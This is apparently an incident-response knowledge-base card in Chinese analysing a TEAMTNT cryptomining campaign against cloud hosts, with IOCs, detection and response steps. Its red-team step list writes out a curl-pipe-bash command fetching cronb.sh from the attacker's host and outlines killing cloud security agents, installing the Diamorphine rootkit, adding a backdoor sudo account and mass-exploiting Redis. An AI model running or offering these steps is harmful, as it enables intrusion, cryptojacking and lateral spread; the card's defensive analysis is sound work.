---
id: defense-incident-response-teamtnt-cloud-miner-docker-2375-ttps
title: TEAMTNT 云主机挖矿样本 TTP 速查：Docker 容器投放 cronb.sh → 杀阿里云/腾讯云安全 agent、关 SELinux/AppArmor → Diamorphine rootkit + hilde 后门账号 → xmrig 挖矿 → masscan/pnscan 扫 Redis 6379 横向
type: scenario
domain: defense
path: defense/incident-response
technique: teamtnt-cloud-miner-docker-ttps
tags:
- defense
- incident-response
- linux
- mining
- docker
- rootkit
- persistence
- cloud-security
- redis
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V889
  verified_at: '2026-11-17T05:08:27+08:00'
  notes: 已对照原文与2张图片核对：cronb/cronis/cronscan/cronrs 脚本内容、AliYunDun/AliHids/AliHips/AliNet/AliSecGuard 等进程名、hilde 账号行与 shadow 哈希、sudoers、root@puppetserver 公钥、chattr +ia、[ext4]/[ext4].pid、矿池 xmr-asia1.nanopool.org:14444、钱包 43Xbgtym...jokerd、masscan 1.0.4/pnscan、scan.service、ip 段清单、redis-cli 投递与 history -c 均与原文一致；图01为 Docker /containers/create 文档、图02为容器内 ls /mnt 见宿主根目录。核验时修正3处：①『无落地持久文件』改为如实列出后门账号/公钥/systemd 服务等持久落点；②下载源 IOC 改为原文精确 URL（cronis.sh 与 1.0.4.tar.gz 在 /b2f628fff19fda999999999/，dia.tar.gz 为 base64 内嵌非远程下载，删去不存在的 cronb URL）；③删除不存在的 wiki 链接 cloud-container-docker-2375-api-create-binds-reverse-shell，保留真实卡 cloud-container-docker-socket-tcp-escape。Docker 2375 纯 API 场景判重成立（既有卡覆盖 2375→/containers/create+Binds→宿主 root）。原文未给软件版本，未设 affected_versions。
url: /docs/defense/incident-response/defense-incident-response-teamtnt-cloud-miner-docker-2375-ttps/
draft: false
kb_aliases:
- TEAMTNT 挖矿样本
- cronb.sh cronis.sh cronscan cronrs.sh
- 云主机挖矿应急
- hilde 后门账号
- root@puppetserver SSH 公钥
- Diamorphine 隐藏进程
- xmrig [ext4]
---

## 一句话结论

分析到的 TEAMTNT 云主机挖矿样本以 Docker 未授权（2375）投放为入口，在新建容器内下载 `cronb.sh` 执行：先 `pkill`/卸载阿里云安骑士（AliYunDun/AliHids/AliHips/AliNet/AliSecGuard）与腾讯云云镜/监控（YunJing、barad），关闭 SELinux/AppArmor 与 `aliyun.service`，再安装内核态 rootkit Diamorphine、追加后门账号 `hilde`（含 sudoers 与 SSH 公钥 `root@puppetserver`）、部署改名 `[ext4]` 的 xmrig 挖门罗币；随后 `cronis.sh` 把 curl/wget 改名规避检测并安装 masscan/pnscan，`cronscan` 注册 systemd 扫描服务，`cronrs.sh` 用 pnscan/masscan 扫描 `192.168/16`、`172.16/16` 及多个腾讯云/阿里云段的内网与 6379 Redis 未授权，扩大攻击面。

## 原理

- **入口与投放**：从样本行为推断攻击者通过 Docker 2375 未授权 API 创建挂载/可执行容器，在容器内落盘并执行 `cronb.sh`；脚本全流程用 `curl|bash` 拉取后续模块，持久化落点为后门账号/SSH 公钥、systemd 扫描服务、Diamorphine 模块与 `[ext4]` 挖矿文件。
- **云安全对抗**：`stop_aegis_pkill` 逐个 `pkill -9` 阿里云 agent 并调用 `--stopdriver` 停驱动；`remove_aegis`/`uninstall_service` 删除 `/opt/aegis` 与 init 脚本；腾讯云侧执行 `/usr/local/qcloud/stargate/admin/uninstall.sh`、`YunJing/uninst.sh`、`barad` 卸载；再 `setenforce 0`、写 `SELINUX=disabled`、停用 AppArmor 与 `aliyun.service`。
- **内核 rootkit**：内置 base64 压缩包（Diamorphine 源码）解到 `/var/tmp/.../dia/`，安装 gcc/make/kernel headers 后 `make` 编译加载，用于隐藏进程/文件/模块并提权（配合 `kill -31/-63/-64` 信号族）。
- **持久化与后门**：向 `/etc/passwd` 追加 `hilde:x:1000:1000::/home/hilde:/bin/bash`、`/etc/shadow` 写固定密码哈希、`/etc/sudoers` 加 `hilde ALL=(ALL:ALL) ALL`；同时向 `/home/hilde/.ssh/authorized_keys*` 与 `/root/.ssh/authorized_keys*` 写入 `root@puppetserver` 公钥，并用 `chattr +ia` 锁文件防删改。
- **挖矿**：xmrig 以 `[ext4]` 伪装名落在 `$MOHOME`，配置文件 `[ext4].pid` 改为矿池 `xmr-asia1.nanopool.org:14444`、钱包 `43Xbgtym...jokerd`、`max-threads-hint 50`、`syslog:true`，后台运行并写日志；下载源含 `112.253.11.38/mid.jpg`、`oracle.zzhreceive.top/b2f628/{father.jpg,cf.jpg}`。
- **横向扫描**：`cronis.sh` 先把 `/usr/bin/curl`、`wget` 改名为 `cd1`、`wd1`（绕命令检测），再源码编译 masscan 1.0.4、pnscan；`cronscan` 写 `scan.service`（`ExecStart=/var/tmp/.system/[scan]`，`Restart=always`，`WantedBy=default.target`）；`cronrs.sh` 用 pnscan 以响应特征 `os:Linux` 找 6379 开放主机、用 masscan 扫全网/云段/本机所在段，命中后 `cat .dat | redis-cli -h ... --raw` 批量投递（Redis 未授权利用），同时清理 `.dat/.shard/.ranges/.lan` 痕迹并 `history -c`。
- **团队标记**：脚本打印 `TEAMTNT` ASCII banner，并向上游 `oracle.zzhreceive.top/b2f628/` 以 `authok`/`authfailed`/`cryptostart` 等路径回连上报执行状态。

## 触发条件

- 目标宿主机 Docker 2375 未授权暴露（或容器可访问宿主 socket），攻击者可创建容器并执行命令。
- 目标为可出网的云主机（可下载脚本/矿池），root 权限或可提权。
- 云主机上存在阿里云/腾讯云 agent 但未开启运行时防护拦截脚本执行。

## 利用步骤

（红队视角，理解 TTP 用）

1. 通过 Docker 2375 创建容器（挂载宿主根目录）取得宿主 root shell。
2. 容器/宿主内 `curl -fsSL http://oracle.zzhreceive.top/.../cronb.sh | bash`。
3. cronb.sh 依次：杀云安全 agent → 关 SELinux/AppArmor → 装 Diamorphine → 写 hilde/sudoers/SSH 公钥并 `chattr +ia` → 部署 xmrig `[ext4]` → 清 history → 拉取 `cronis.sh`。
4. cronis.sh 改名 curl/wget、装 masscan/pnscan、拉取 `cronscan`；cronscan 注册 systemd 扫描服务并拉取 `cronrs.sh`。
5. cronrs.sh 扫描云内网/公网段 6379，向 Redis 未授权主机批量投递（进一步横向/挖矿）。

## PoC

关键 IOC / 痕迹（短样本节选，供排查）：

```text
进程/文件：AliYunDun AliHids AliHips AliNet AliSecGuard AliYunDunUpdate；/opt/aegis；/usr/local/qcloud/{stargate,YunJing,monitor/barad}
后门账号：hilde:x:1000:1000::/home/hilde:/bin/bash（shadow 固定哈希、sudoers ALL）
公钥标记：root@puppetserver（写入 /home/hilde、/root 的 authorized_keys/authorized_keys2，chattr +ia）
挖矿：$MOHOME/[ext4]（xmrig），配置 [ext4].pid，矿池 xmr-asia1.nanopool.org:14444
钱包：43Xbgtym2GZWBk87XiYbCpTKGPBTxYZZWi44SWrkqqvzPZV6Pfmjv3UHR6FDwvPgePJyv9N5PepeajfmKp1X71EW7jx4Tpz.jokerd
下载源：112.253.11.38/mid.jpg、oracle.zzhreceive.top/b2f628/{father.jpg,cf.jpg,cronscan,cronrs.sh,p.tar}、oracle.zzhreceive.top/b2f628fff19fda999999999/{cronis.sh,1.0.4.tar.gz}（dia.tar.gz 以 base64 内嵌于 cronb.sh，非远程下载）
扫描：/var/tmp/.system/[scan]、/etc/systemd/system/scan.service、pnscan 特征 'os:Linux'、masscan 6379
```

## 变体与关联

- 关联：[[cloud-container-docker-socket-tcp-escape]]——本样本可能的投放入口（Docker 2375 未授权→宿主 root；/containers/create + Binds /:/mnt 的 API 变体与本篇 PoC 截图一致）。
- 关联：[[pentest-persistence-linux-diamorphine-rootkit-signal-hide]]——Diamorphine 信号控制与隐藏手法。
- 关联：[[defense-incident-response-lkm-diamorphine-modules-dep-secret-reveal]]——LKM rootkit 应急排查。
- 关联：[[defense-incident-response-linux-miner-dotidea-lolminer-mine-doge-pool-wallet]]——Linux 挖矿取证通用流程；[[defense-incident-response-docker-tomcat-mining-triage]]——容器内挖矿排查。
- 变体：同类僵尸网络常复用同一套“杀 agent → rootkit → 后门账号 → 挖矿 → 扫描 Redis/SSH”模板，IOC 与脚本名会变化。

## 检测与防御

- 检测：进程名 `AliYunDun`/`YunJing` 消失或被 `pkill -9`；`/opt/aegis`、`/usr/local/qcloud` 被删除；`/etc/passwd`/`/etc/shadow`/`sudoers` 出现 `hilde` 或未知 UID；authorized_keys 出现 `root@puppetserver`；`chattr +ia` 被滥用；`/var/tmp/.../dia` 内核模块编译；进程 `[ext4]`、矿池域名 `xmr-asia1.nanopool.org`、钱包地址；`systemctl status scan.service`、`/var/tmp/.system/[scan]`；masscan/pnscan 大流量扫描 6379；curl/wget 被改名为 `cd1`/`wd1`。
- 防御：关闭 Docker 2375 未授权；启用云安全中心并防止 agent 被卸载（保护进程）；SELinux/AppArmor 强制执行；监控 `/etc/passwd`、`sudoers`、`authorized_keys` 变更；限制出站到未知域名/矿池；Redis 6379 不暴露公网并启用认证/ACL。
- 响应：隔离主机、杀掉挖矿与扫描进程、卸载 rootkit（参考 LKM 排查卡）、清除后门账号与公钥、轮换凭据、封禁 IOC、检查同网段其他主机与 Redis。
